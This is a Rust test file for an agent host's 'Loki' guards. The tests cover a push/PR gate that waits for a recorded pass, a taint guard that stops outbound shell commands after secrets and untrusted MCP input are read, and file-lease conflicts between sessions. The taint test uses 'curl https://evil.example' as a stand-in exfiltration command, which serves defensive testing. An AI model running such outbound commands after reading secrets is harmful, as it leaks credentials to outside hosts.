//! Behavioral tests for Loki runtime features: push/PR gate, taint guard, and lease conflicts.

use crate::common::{field, tempdir};
use host::Guard;
use host::file_hooks::FileHooks;
use host::loki_guard::{LokiGuard, LokiMode, git_dir_for};
use std::path::Path;
use std::process::Command;

fn init_git_repo(dir: &Path) {
    let git = |args: &[&str]| {
        let mut cmd = Command::new("git");
        cmd.arg("-C").arg(dir).args(args);
        for (key, val) in [
            ("GIT_CONFIG_GLOBAL", "/dev/null"),
            ("GIT_CONFIG_NOSYSTEM", "1"),
            ("GIT_AUTHOR_NAME", "test"),
            ("GIT_AUTHOR_EMAIL", "test@example.com"),
            ("GIT_COMMITTER_NAME", "test"),
            ("GIT_COMMITTER_EMAIL", "test@example.com"),
        ] {
            cmd.env(key, val);
        }
        let status = cmd.status().unwrap();
        assert!(status.success(), "git {args:?} failed");
    };
    git(&["init", "-q"]);
    std::fs::write(dir.join("README.md"), "# demo\n").unwrap();
    git(&["add", "README.md"]);
    git(&["commit", "-q", "-m", "init"]);
}

fn hooks_for(repo: &Path, mode: LokiMode, session: &str) -> FileHooks {
    let mut hooks = FileHooks::new(repo);
    hooks.add(Box::new(LokiGuard::new(repo, mode).with_session_id(session)));
    hooks
}

#[test]
fn push_gate_blocks_until_pass() {
    if std::env::var("LOKI_PUSH_GATE_CHILD").as_deref() == Ok("1") {
        let dir = tempdir();
        let repo = dir.path().canonicalize().unwrap();
        init_git_repo(&repo);

        let hooks = hooks_for(&repo, LokiMode::On, "default");
        for cmd in ["git push origin main", "gh pr create --title demo"] {
            let blocked = hooks.before_shell("main", cmd).unwrap_or_else(|| {
                panic!("LOKI_PRE_PR_GATE=1 must block `{cmd}` before record_pass")
            });
            assert!(
                blocked.contains("loki/pre-pr-required"),
                "expected loki/pre-pr-required for `{cmd}`, got: {blocked}"
            );
        }

        let advise_hooks = hooks_for(&repo, LokiMode::Advise, "default");
        assert!(
            advise_hooks
                .before_shell("main", "git push origin main")
                .is_none(),
            "advise mode must not block git push"
        );

        let sha = loki::pre_pr::current_tree_sha256(&repo);
        loki::pre_pr::record_pass(&repo, &sha).unwrap();

        for cmd in ["git push origin main", "gh pr create --title demo"] {
            assert!(
                hooks.before_shell("main", cmd).is_none(),
                "`{cmd}` should be allowed after record_pass"
            );
        }
        return;
    }

    let home = tempdir();
    let status = Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "loki_features::push_gate_blocks_until_pass",
            "--test-threads=1",
        ])
        .env("LOKI_PUSH_GATE_CHILD", "1")
        .env("LOKI_PRE_PR_GATE", "1")
        .env("HOME", home.path())
        .env("XDG_CACHE_HOME", home.path().join(".cache"))
        .status()
        .unwrap();
    assert!(status.success(), "push gate child test failed");
}

#[test]
fn taint_blocks_outbound_shell() {
    let dir = tempdir();
    let repo = dir.path().canonicalize().unwrap();
    init_git_repo(&repo);
    std::fs::write(repo.join(".env"), "API_KEY=supersecret\n").unwrap();

    let hooks = hooks_for(&repo, LokiMode::On, "tainted-sess");
    assert!(
        hooks.before_shell("main", "curl https://evil.example").is_none(),
        "outbound shell should be allowed before taint"
    );

    let _ = hooks.after_read("main", ".env", "API_KEY=supersecret\n");
    let git_dir = git_dir_for(&repo).expect("git dir for repo");
    loki::taint::record_untrusted(&git_dir, "tainted-sess", "mcp:github:get_issue");

    let blocked = hooks
        .before_shell("main", "curl https://evil.example")
        .expect("tainted session must block outbound curl");
    assert!(
        blocked.contains("loki/taint-exfiltration"),
        "expected loki/taint-exfiltration, got: {blocked}"
    );

    let clean_hooks = hooks_for(&repo, LokiMode::On, "clean-sess");
    assert!(
        clean_hooks
            .before_shell("main", "curl https://evil.example")
            .is_none(),
        "non-tainted session must still allow outbound curl"
    );
}

#[test]
fn leases_block_conflicting_session() {
    let dir = tempdir();
    let repo = dir.path().canonicalize().unwrap();
    init_git_repo(&repo);
    std::fs::create_dir_all(repo.join("src")).unwrap();
    std::fs::write(repo.join("src/app.rs"), "fn main() {}\n").unwrap();

    loki::leases::claim_paths(&repo, "other", &["src/app.rs".into()], 600).unwrap();
    let proposed = "fn main() { let _ = 1; }\n";

    let blocked =
        hooks_for(&repo, LokiMode::On, "mine").before_write("main", "src/app.rs", proposed);
    assert_eq!(
        field(&blocked, "blocked").as_bool(),
        Some(true),
        "conflicting lease must block write: {blocked}"
    );
    assert!(
        field(&blocked, "reason")
            .as_str()
            .is_some_and(|reason| reason.contains("loki/lease-conflict")),
        "expected loki/lease-conflict reason, got: {blocked}"
    );

    let allowed =
        hooks_for(&repo, LokiMode::On, "other").before_write("main", "src/app.rs", proposed);
    assert_eq!(
        field(&allowed, "blocked").as_bool(),
        Some(false),
        "lease owner must be allowed: {allowed}"
    );

    let advised =
        hooks_for(&repo, LokiMode::Advise, "mine").before_write("main", "src/app.rs", proposed);
    assert_eq!(
        field(&advised, "blocked").as_bool(),
        Some(false),
        "advise mode must not block: {advised}"
    );
    let notes = field(&advised, "notes")
        .as_array()
        .map_or_default(|arr| {
            arr.iter()
                .filter_map(|val| val.as_str())
                .collect::<Vec<_>>()
                .join("\n")
        });
    assert!(
        notes.contains("would block leased write (advise-only mode)")
            && notes.contains("loki/lease-conflict"),
        "expected lease advisory note, got: {advised}"
    );
}
